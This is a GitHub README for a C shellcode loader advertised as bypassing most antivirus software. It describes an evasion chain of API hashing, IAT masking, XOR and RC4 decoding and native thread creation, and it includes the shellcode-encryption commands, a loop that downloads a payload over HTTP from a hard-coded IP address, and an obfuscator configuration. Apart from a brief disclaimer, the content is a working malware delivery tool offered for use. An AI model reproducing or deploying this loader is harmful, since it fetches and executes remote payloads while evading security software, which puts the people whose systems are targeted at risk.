# pLoader-BypassAV
loader written in C bypasses most antivirus programs.

https://github.com/user-attachments/assets/718b330c-95d3-4323-9f75-6fbcee952c27
```
API Hash -> IAT Mask -> XOR Decode -> HTTP GET -> RC4 -> NtAlloc(RW) -> Copy -> NtProtect(RX) -> NtCreateThread -> NtWait
```
A detailed description is provided below 

### Encrypt shellcode
`RC4 Encrypt\main.c`
```
unsigned char key[] = "Sup333RStr0ngK333y"; <--- replace key

PS Z:\maldev\RC4 Ecrypt> .\encode.exe .\calc.bin .\calc_enc.bin
[+] Read 276 bytes from .\calc.bin
[+] Wrote 276 bytes to .\calc_enc.bin
```
### Replace the bytes in this section of code
`pLoader.c`
```
    pBytes = (PBYTE)LocalAlloc(LPTR, 276); // <- your shellcode bytes 
    if (pBytes == NULL) {
        bSTATE = FALSE; goto _EndOfFunction;
    }

    while (sSize < 276) {    // <- your shellcode bytes 
        DWORD dwChunk = 0;
        BOOL ok = InternetReadFile(
            hInternetFile,
            pBytes + sSize,
            (DWORD)(276 - sSize),  // <- your shellcode bytes 
            &dwChunk);
```


### XOR Obfuscation
`obfuscator.py`
```
url = "http://192.168.0.105:2222/agent.bin"
key = b"Sup333RStr0ngK333y"
```
This project is intended solely for educational and research purposes and must not be used for any illegal or unauthorized activities. If personal use violates security laws, the consequences are not attributable to any specific individual.
### Reference
https://www.ired.team/offensive-security/defense-evasion/windows-api-hashing-in-malware

https://github.com/manesec/shellcodeloader4mane

https://github.com/Maldev-Academy/ApiHashing

